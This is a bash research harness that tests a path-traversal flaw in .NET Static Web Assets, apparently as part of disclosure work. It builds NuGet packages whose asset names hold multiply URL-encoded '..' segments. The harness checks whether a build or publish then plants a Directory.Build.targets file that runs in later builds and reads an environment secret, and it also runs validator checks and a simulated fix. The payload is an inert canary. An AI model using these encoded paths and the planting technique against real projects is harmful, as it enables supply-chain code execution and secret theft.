#!/usr/bin/env bash
# E161 R5 -- .NET SDK Static Web Assets re-decode: execution rung on the public runner,
# default-template checks, prerequisite-lowering variants, controls, a product-targets
# containment simulation (repair), a synthetic build-step secret canary, and the
# NuGet.Packaging entry-validation check used by nuget.org's upload path.
#
# ALL payloads are inert text/targets. The only effects are: a canary target writes a text
# file in the directory of the imported Directory.Build.targets when a build imports it,
# and the same target records a synthetic environment marker. No arm runs outside /tmp.
set -o pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
DN="$HOME/e161-sdk/dotnet"
FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-r5
SDK=11.0.101
TFM=net11.0
WEBROOT='contentFiles/any/any/wwwroot'
NATIVE='runtimes/browser-wasm/native'
Z='%2525252e%2525252e/'
ZP='%25252e%25252e/'
L1='%252e%252e%252f'
L3='%2525252e%2525252e%2525252f'
ROOT='%25252e%25252e%25252f'
export NUGET_PACKAGES="$W/nuget"
export DOTNET_CLI_HOME="$W/home"
SECRET="${E161_CI_SECRET:-}"
rm -rf "$W"; mkdir -p "$W/feed" "$W/fx" "$W/nuget" "$W/home"
RES="$W/RESULTS.txt"; : > "$RES"

say() { echo "R5|$*"; }
record() { echo "$*" >> "$RES"; }
sha() { sha256sum "$1" 2>/dev/null | cut -d' ' -f1; }
exists() { [ -e "$1" ] && echo yes || echo no; }
secret_read() { if [ -n "$SECRET" ] && grep -Fq "secret=$SECRET" "$1" 2>/dev/null; then echo yes; else echo no; fi; }

PAY="$W/fx/payload.targets"
cat > "$PAY" <<'X'
<Project>
  <Target Name="E161R5Canary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-R5-CANARY.txt"
      Lines="R5|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
X
PAY_SHA="$(sha "$PAY")"
say "PAYLOAD|sha=$PAY_SHA|secret_env_len=${#SECRET}"

prep_root() {
  local root="$1"
  mkdir -p "$root"
  printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$SDK" > "$root/global.json"
  cat > "$root/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="lab" value="$W/feed" />
    <add key="nuget.org" value="https://api.nuget.org/v3/index.json" />
  </packageSources>
</configuration>
N
}

addref() {
  python3 - "$1" "$2" <<'PY'
import sys
p, refs = sys.argv[1], sys.argv[2]
s = open(p, encoding='utf-8-sig').read()
s = s.replace('</Project>', '  <ItemGroup>\n' + refs + '\n  </ItemGroup>\n\n</Project>')
open(p, 'w', encoding='utf-8').write(s)
PY
}

tpl_web() {
  local root="$1" refs="$2"
  prep_root "$root"
  ( cd "$root" && "$DN" new web -n Victim --no-restore >/dev/null 2>&1 )
  addref "$root/Victim/Victim.csproj" "$refs"
}
tpl_wasm() {
  local root="$1" refs="$2"
  prep_root "$root"
  ( cd "$root" && "$DN" new blazorwasm -n Victim --no-restore >/dev/null 2>&1 )
  addref "$root/Victim/Victim.csproj" "$refs"
}
min_web() {
  local root="$1" refs="$2"
  prep_root "$root"; mkdir -p "$root/Victim"
  cat > "$root/Victim/Victim.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk.Web">
  <PropertyGroup>
    <TargetFramework>net11.0</TargetFramework>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
  </PropertyGroup>
</Project>
C
  cat > "$root/Victim/Program.cs" <<'P'
var builder = WebApplication.CreateBuilder(args);
var app = builder.Build();
app.MapStaticAssets();
app.Run();
P
  addref "$root/Victim/Victim.csproj" "$refs"
}
min_wasm() {
  local root="$1" refs="$2"
  prep_root "$root"; mkdir -p "$root/Victim"
  cat > "$root/Victim/Victim.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk.BlazorWebAssembly">
  <PropertyGroup>
    <TargetFramework>net11.0</TargetFramework>
    <Nullable>enable</Nullable>
    <ImplicitUsings>enable</ImplicitUsings>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.AspNetCore.Components.WebAssembly" Version="11.0.1" />
  </ItemGroup>
</Project>
C
  cat > "$root/Victim/Program.cs" <<'P'
using Microsoft.AspNetCore.Components.WebAssembly.Hosting;
var builder = WebAssemblyHostBuilder.CreateDefault(args);
await builder.Build().RunAsync();
P
  addref "$root/Victim/Victim.csproj" "$refs"
}

two_build() { # label proj plantroot canaryfile [extra dotnet args...]
  local label="$1" proj="$2" proot="$3" cf="$4"; shift 4
  local rc1 rc2 pl cy sr psha
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n "$@" > "$proj/build1.log" 2>&1 ); rc1=$?
  pl=$(exists "$proot/Directory.Build.targets"); psha=$(sha "$proot/Directory.Build.targets")
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n "$@" > "$proj/build2.log" 2>&1 ); rc2=$?
  cy=$(exists "$cf"); sr=$(secret_read "$cf")
  say "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy|secret_read=$sr"
  record "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy|secret_read=$sr"
  if [ "$pl" = yes ]; then say "PLANTLS|$label|$(ls -l "$proot/Directory.Build.targets" 2>/dev/null)"; fi
  if [ "$cy" = yes ]; then
    say "CANARYLINE|$label|$(sed -E 's/\|secret=.*/|secret=<redacted>/' "$cf" | head -1)"
  fi
  if [ "$rc1" != 0 ]; then
    grep -h -i -e "error " -e "error:" "$proj/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/R5|ERR1|$label|/"
  fi
  if [ "$rc2" != 0 ]; then
    grep -h -i -e "error " -e "error:" "$proj/build2.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/R5|ERR2|$label|/"
  fi
}

# ------------------------------------------------------------------ inert payloads / packages
say "RUN|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)|host=$(uname -srm)"
"$DN" --list-sdks
say "SDK_PINNED=$SDK"

python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WebAtk.1.0.0.nupkg" Lab.R5WebAtk 1.0.0 true Content \
  "$WEBROOT/${Z}${Z}${Z}${Z}Directory.Build.targets=$PAY" \
  "$WEBROOT/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WebCtl.1.0.0.nupkg" Lab.R5WebCtl 1.0.0 true Content \
  "$WEBROOT/u/u/u/u/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WebNoCto.1.0.0.nupkg" Lab.R5WebNoCto 1.0.0 false Content \
  "$WEBROOT/${Z}${Z}${Z}${Z}Directory.Build.targets=$PAY" \
  "$WEBROOT/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WebBaNone.1.0.0.nupkg" Lab.R5WebBaNone 1.0.0 true None \
  "$WEBROOT/${Z}${Z}${Z}${Z}Directory.Build.targets=$PAY" \
  "$WEBROOT/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WebLit.1.0.0.nupkg" Lab.R5WebLit 1.0.0 true Content \
  "$WEBROOT/../../../../Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WasmAtk.1.0.0.nupkg" Lab.R5WasmAtk 1.0.0 false None \
  "$NATIVE/${L1}${L1}${L1}${L3}${L3}${L3}Directory.Build.targets=$PAY" \
  "${ROOT}${ROOT}${ROOT}Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg5.py" "$W/feed/Lab.R5WasmCtl.1.0.0.nupkg" Lab.R5WasmCtl 1.0.0 false None \
  "$NATIVE/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkwrap5.py" "$W/feed/Lab.R5WrapWeb.1.0.0.nupkg" Lab.R5WrapWeb 1.0.0 Lab.R5WebAtk 1.0.0 "$TFM" >/dev/null
python3 "$FIX/mkwrap5.py" "$W/feed/Lab.R5WrapWasm.1.0.0.nupkg" Lab.R5WrapWasm 1.0.0 Lab.R5WasmAtk 1.0.0 "$TFM" >/dev/null
python3 "$FIX/mkwrap5.py" "$W/feed/Lab.R5WrapWasmCtl.1.0.0.nupkg" Lab.R5WrapWasmCtl 1.0.0 Lab.R5WasmCtl 1.0.0 "$TFM" >/dev/null
say "PACKAGES|feed=$W/feed|count=$(ls "$W/feed" | wc -l)|payload_sha=$PAY_SHA"

# ------------------------------------------------------------------ route 1: known-baseline minimal
echo "### R5 ARM W1-MIN-ATK -- baseline contentFiles route, minimal stock web project, direct reference"
R="$W/w1minatk"; min_web "$R" '<PackageReference Include="Lab.R5WebAtk" Version="1.0.0" />'
two_build "W1-MIN-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
echo "### R5 ARM W1-MIN-CTL -- same package bytes, plain asset names"
R="$W/w1minctl"; min_web "$R" '<PackageReference Include="Lab.R5WebCtl" Version="1.0.0" />'
two_build "W1-MIN-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ route 1: real web template
echo "### R5 ARM W1-TPL-ATK -- stock 'dotnet new web' template, direct reference"
R="$W/w1tplatk"; tpl_web "$R" '<PackageReference Include="Lab.R5WebAtk" Version="1.0.0" />'
two_build "W1-TPL-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
echo "### R5 ARM W1-TPL-CTL -- stock web template, plain asset names"
R="$W/w1tplctl"; tpl_web "$R" '<PackageReference Include="Lab.R5WebCtl" Version="1.0.0" />'
two_build "W1-TPL-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ route 1: can the direct reference be removed?
echo "### R5 ARM W1-TRANS -- stock web template, lib-only wrapper only (attack package transitive)"
R="$W/w1trans"; tpl_web "$R" '<PackageReference Include="Lab.R5WrapWeb" Version="1.0.0" />'
two_build "W1-TRANS" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ route 1: contentFiles metadata variants
echo "### R5 ARM W1-NOCTO -- attack package with contentFiles copyToOutput=false"
R="$W/w1nocto"; tpl_web "$R" '<PackageReference Include="Lab.R5WebNoCto" Version="1.0.0" />'
two_build "W1-NOCTO" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
echo "### R5 ARM W1-BANONE -- attack package with contentFiles buildAction=None"
R="$W/w1banone"; tpl_web "$R" '<PackageReference Include="Lab.R5WebBaNone" Version="1.0.0" />'
two_build "W1-BANONE" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ literal '..' entry: restore containment
echo "### R5 ARM W1-LIT -- literal '..' entry (no encoding); NuGet restore must refuse it"
R="$W/w1lit"; tpl_web "$R" '<PackageReference Include="Lab.R5WebLit" Version="1.0.0" />'
( cd "$R/Victim" && "$DN" restore > "$R/Victim/restore.log" 2>&1 ); lrc=$?
lsay=$(grep -h -i -e "NU1402" -e "unsafe for extraction" -e "error" "$R/Victim/restore.log" 2>/dev/null | sed 's/^ *//' | head -3 | tr '\n' ' ')
say "ARM|W1-LIT|restore_rc=$lrc|nu1402=$(grep -c -i 'NU1402' "$R/Victim/restore.log" 2>/dev/null || true)|planted=$(exists "$R/Victim/Directory.Build.targets")"
say "LIT|W1-LIT|$lsay"
record "ARM|W1-LIT|restore_rc=$lrc|nu1402=$(grep -c -i 'NU1402' "$R/Victim/restore.log" 2>/dev/null || true)|planted=$(exists "$R/Victim/Directory.Build.targets")"

# ------------------------------------------------------------------ route 2: minimal Blazor WASM, transitive
echo "### R5 ARM W2-MIN-ATK -- baseline Blazor WASM project, lib-only wrapper, attack package transitive"
R="$W/w2minatk"; min_wasm "$R" '<PackageReference Include="Lab.R5WrapWasm" Version="1.0.0" />'
two_build "W2-MIN-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
echo "### R5 ARM W2-MIN-CTL -- same wrapper shape, plain native asset name"
R="$W/w2minctl"; min_wasm "$R" '<PackageReference Include="Lab.R5WrapWasmCtl" Version="1.0.0" />'
two_build "W2-MIN-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ route 2: real Blazor WASM template
echo "### R5 ARM W2-TPL-ATK -- stock 'dotnet new blazorwasm' template, attack package transitive"
R="$W/w2tplatk"; tpl_wasm "$R" '<PackageReference Include="Lab.R5WrapWasm" Version="1.0.0" />'
two_build "W2-TPL-ATK" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
echo "### R5 ARM W2-TPL-CTL -- stock Blazor WASM template, plain native asset name"
R="$W/w2tplctl"; tpl_wasm "$R" '<PackageReference Include="Lab.R5WrapWasmCtl" Version="1.0.0" />'
two_build "W2-TPL-CTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ publish -o and an unrelated sibling
echo "### R5 ARM PUB-ATK -- dotnet publish -o out writes <repo>/Directory.Build.targets; sibling build imports it"
REPO="$W/pubatk/repo"; prep_root "$REPO"; mkdir -p "$REPO/src"
( cd "$REPO/src" && "$DN" new web -n Victim --no-restore >/dev/null 2>&1 )
addref "$REPO/src/Victim/Victim.csproj" '<PackageReference Include="Lab.R5WebAtk" Version="1.0.0" />'
mkdir -p "$REPO/src/Sibling"
cat > "$REPO/src/Sibling/Sibling.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework></PropertyGroup>
</Project>
C
echo 'System.Console.WriteLine("sibling");' > "$REPO/src/Sibling/Program.cs"
( cd "$REPO/src/Victim" && "$DN" publish -o out -nodeReuse:false -v:n > "$REPO/src/Victim/publish.log" 2>&1 ); prc=$?
rp=$(exists "$REPO/Directory.Build.targets"); vp=$(exists "$REPO/src/Victim/Directory.Build.targets")
( cd "$REPO/src/Sibling" && "$DN" build -nodeReuse:false -v:n > "$REPO/src/Sibling/build.log" 2>&1 ); src=$?
cy=$(exists "$REPO/E161-R5-CANARY.txt"); sr=$(secret_read "$REPO/E161-R5-CANARY.txt")
say "ARM|PUB-ATK|publish_rc=$prc|repo_planted=$rp|victim_planted=$vp|sibling_rc=$src|repo_canary=$cy|secret_read=$sr"
record "ARM|PUB-ATK|publish_rc=$prc|repo_planted=$rp|victim_planted=$vp|sibling_rc=$src|repo_canary=$cy|secret_read=$sr"
[ "$cy" = yes ] && say "CANARYLINE|PUB-ATK|$(sed -E 's/\|secret=.*/|secret=<redacted>/' "$REPO/E161-R5-CANARY.txt" | head -1)"
[ "$cy" = yes ] && say "SIBLINGCANARY|PUB-ATK|$(cat "$REPO/E161-R5-CANARY.txt" 2>/dev/null | sed -E 's/\|secret=.*/|secret=<redacted>/' | head -1)"

echo "### R5 ARM PUB-CTL -- same publish shape, plain asset names"
REPO="$W/pubctl/repo"; prep_root "$REPO"; mkdir -p "$REPO/src"
( cd "$REPO/src" && "$DN" new web -n Victim --no-restore >/dev/null 2>&1 )
addref "$REPO/src/Victim/Victim.csproj" '<PackageReference Include="Lab.R5WebCtl" Version="1.0.0" />'
mkdir -p "$REPO/src/Sibling"
cat > "$REPO/src/Sibling/Sibling.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework></PropertyGroup>
</Project>
C
echo 'System.Console.WriteLine("sibling");' > "$REPO/src/Sibling/Program.cs"
( cd "$REPO/src/Victim" && "$DN" publish -o out -nodeReuse:false -v:n > "$REPO/src/Victim/publish.log" 2>&1 ); prc=$?
rp=$(exists "$REPO/Directory.Build.targets"); vp=$(exists "$REPO/src/Victim/Directory.Build.targets")
( cd "$REPO/src/Sibling" && "$DN" build -nodeReuse:false -v:n > "$REPO/src/Sibling/build.log" 2>&1 ); src=$?
cy=$(exists "$REPO/E161-R5-CANARY.txt")
say "ARM|PUB-CTL|publish_rc=$prc|repo_planted=$rp|victim_planted=$vp|sibling_rc=$src|repo_canary=$cy"
record "ARM|PUB-CTL|publish_rc=$prc|repo_planted=$rp|victim_planted=$vp|sibling_rc=$src|repo_canary=$cy"

# ------------------------------------------------------------------ P3: NuGet.Packaging entry validation
echo "### R5 SECTION P3V -- NuGet.Packaging ValidatePackageEntriesAsync on encoded and literal packages"
V="$W/p3"; mkdir -p "$V"
cat > "$V/P3.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <ImplicitUsings>enable</ImplicitUsings>
    <Nullable>enable</Nullable>
  </PropertyGroup>
  <ItemGroup><PackageReference Include="NuGet.Packaging" Version="8.0.1" /></ItemGroup>
</Project>
C
cat > "$V/Program.cs" <<'CS'
using NuGet.Packaging;

foreach (var path in args)
{
    var name = Path.GetFileName(path);
    try
    {
        using var stream = File.OpenRead(path);
        using var reader = new PackageArchiveReader(stream, leaveStreamOpen: false);
        await reader.ValidatePackageEntriesAsync(CancellationToken.None);
        Console.WriteLine($"R5|P3VALIDATOR|ACCEPT|{name}");
    }
    catch (Exception ex)
    {
        Console.WriteLine($"R5|P3VALIDATOR|REJECT|{name}|{ex.GetType().Name}|{ex.Message.Replace(Environment.NewLine, " ").Replace('\r', ' ')}");
    }
}
CS
cat > "$V/NuGet.config" <<'N'
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
( cd "$V" && "$DN" build -nodeReuse:false -v:q > "$V/build.log" 2>&1 ); vrc=$?
say "P3V|build_rc=$vrc"
if [ "$vrc" = 0 ]; then
  ( cd "$V" && "$DN" run --no-build -- "$W/feed/Lab.R5WebAtk.1.0.0.nupkg" "$W/feed/Lab.R5WasmAtk.1.0.0.nupkg" "$W/feed/Lab.R5WebLit.1.0.0.nupkg" > "$V/run.log" 2>&1 )
  sed -n 's/^R5|/R5|/p' "$V/run.log" | head -10
  record "P3V|$(tr '\n' ';' < "$V/run.log" | head -c 600)"
else
  grep -h -i "error" "$V/build.log" | head -3 | sed 's/^/R5|P3VBUILDERR|/'
  record "P3V|build_rc=$vrc|build_failed"
fi

# ------------------------------------------------------------------ repair simulation: copy-sink containment (SDK targets)
echo "### R5 REPAIR -- product-targets containment simulation at the SWA build-copy sink"
SDKT=$(find "$HOME/e161-sdk" -path "*Sdks/Microsoft.NET.Sdk.StaticWebAssets/targets/Microsoft.NET.Sdk.StaticWebAssets.targets" 2>/dev/null | head -1)
say "REPAIR|sdk_targets=$SDKT"
PATCH_OK=no
if [ -n "$SDKT" ] && [ -f "$SDKT" ]; then
  cp "$SDKT" "$SDKT.r5orig"
  python3 - "$SDKT" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding='utf-8-sig').read()
guard = '''
  <Target Name="_E161R5ContainCopy" AfterTargets="_SplitStaticWebAssetsByCopyOptions" BeforeTargets="_BuildCopyStaticWebAssetsPreserveNewest;_BuildCopyStaticWebAssetsAlways;_BuildCopyStaticWebAssetsIfDifferent">
    <Error Condition="'%(_BuildStaticWebAssetsPreserveNewest.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsPreserveNewest.TargetPath)').Contains('..'))" Text="R5|GUARD|blocked preserve-newest: %(_BuildStaticWebAssetsPreserveNewest.TargetPath)" />
    <Error Condition="'%(_BuildStaticWebAssetsCopyAlways.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsCopyAlways.TargetPath)').Contains('..'))" Text="R5|GUARD|blocked copy-always: %(_BuildStaticWebAssetsCopyAlways.TargetPath)" />
    <Error Condition="'%(_BuildStaticWebAssetsIfDifferent.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsIfDifferent.TargetPath)').Contains('..'))" Text="R5|GUARD|blocked if-different: %(_BuildStaticWebAssetsIfDifferent.TargetPath)" />
  </Target>
'''
head, sep, tail = s.rpartition('</Project>')
if not sep:
    print('NO_PROJECT_CLOSE'); sys.exit(1)
open(p, 'w', encoding='utf-8').write(head + guard + tail)
import xml.etree.ElementTree as ET
try:
    ET.parse(p)
except Exception as e:
    open(p, 'w', encoding='utf-8-sig').write(s)
    print('XML_FAIL', e)
    sys.exit(1)
print('PATCHED')
PY
  [ $? = 0 ] && PATCH_OK=yes
  say "REPAIR|sdk_patch=$PATCH_OK"
  # attack + control under the patched copy sink
  R="$W/w1repatk"; tpl_web "$R" '<PackageReference Include="Lab.R5WebAtk" Version="1.0.0" />'
  two_build "W1-REPAIR" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
  grep -h "R5|GUARD" "$R/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5|GUARDERR|W1-REPAIR|/'
  R="$W/w1repctl"; tpl_web "$R" '<PackageReference Include="Lab.R5WebCtl" Version="1.0.0" />'
  two_build "W1-REPAIRCTL" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
  grep -h "R5|GUARD" "$R/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5|GUARDERR|W1-REPAIRCTL|/'
  [ -f "$SDKT.r5orig" ] && mv "$SDKT.r5orig" "$SDKT"
  say "REPAIR|sdk_targets_restored=$([ -f "$SDKT.r5orig" ] && echo no || echo yes)"
else
  say "REPAIR|SKIPPED|no-sdk-targets"
  record "REPAIR|SKIPPED|no-sdk-targets"
fi

# ------------------------------------------------------------------ repair simulation: materialization sink (WebAssembly pack targets)
echo "### R5 REPAIR-WASM -- product-targets containment simulation at the WASM framework-asset materialization"
PACKT=$(find "$NUGET_PACKAGES" -path "*microsoft.net.sdk.webassembly.pack/11.0.1/build/Microsoft.NET.Sdk.WebAssembly.Browser.targets" 2>/dev/null | head -1)
say "REPAIRW|pack_targets=$PACKT"
if [ -n "$PACKT" ] && [ -f "$PACKT" ]; then
  R="$W/w2repatk"; tpl_wasm "$R" '<PackageReference Include="Lab.R5WrapWasm" Version="1.0.0" />'
  R2="$W/w2repctl"; tpl_wasm "$R2" '<PackageReference Include="Lab.R5WrapWasmCtl" Version="1.0.0" />'
  ( cd "$R/Victim" && "$DN" restore > "$R/Victim/restore.log" 2>&1 ); rr1=$?
  ( cd "$R2/Victim" && "$DN" restore > "$R2/Victim/restore.log" 2>&1 ); rr2=$?
  say "REPAIRW|restore_rc|atk=$rr1|ctl=$rr2"
  cp "$PACKT" "$PACKT.r5orig"
  python3 - "$PACKT" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding='utf-8-sig').read()
needle = '    <UpdatePackageStaticWebAssets\n      Assets="@(_WasmFrameworkAssets)"'
guard = '''    <Error Condition="'%(_WasmFrameworkAssets.RelativePath)' != '' and $([System.String]::Copy('%(_WasmFrameworkAssets.RelativePath)').Contains('..'))" Text="R5|GUARDW|blocked materialization: %(_WasmFrameworkAssets.RelativePath)" />

'''
if needle not in s:
    print('ANCHOR_NOT_FOUND'); sys.exit(1)
s = s.replace(needle, guard + needle, 1)
open(p, 'w', encoding='utf-8').write(s)
import xml.etree.ElementTree as ET
try:
    ET.parse(p)
except Exception as e:
    open(p, 'w', encoding='utf-8-sig').write(s)
    print('XML_FAIL', e)
    sys.exit(1)
print('PATCHED')
PY
  PA_OK=no; [ $? = 0 ] && PA_OK=yes
  say "REPAIRW|pack_patch=$PA_OK"
  two_build "W2-REPAIR" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt" --no-restore
  grep -h "R5|GUARDW" "$R/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5|GUARDWERR|W2-REPAIR|/'
  two_build "W2-REPAIRCTL" "$R2/Victim" "$R2/Victim" "$R2/Victim/E161-R5-CANARY.txt" --no-restore
  grep -h "R5|GUARDW" "$R2/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5|GUARDWERR|W2-REPAIRCTL|/'
  [ -f "$PACKT.r5orig" ] && mv "$PACKT.r5orig" "$PACKT"
  say "REPAIRW|pack_targets_restored=$([ -f "$PACKT.r5orig" ] && echo no || echo yes)"
else
  say "REPAIRW|SKIPPED|no-pack-targets"
  record "REPAIRW|SKIPPED|no-pack-targets"
fi

# ------------------------------------------------------------------ summary
echo "### R5 SUMMARY"
say "SUMMARY|payload_sha=$PAY_SHA|sdk=$SDK|secret_env_len=${#SECRET}"
while IFS= read -r line; do say "SUMMARY|$line"; done < "$RES"
say "DONE|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
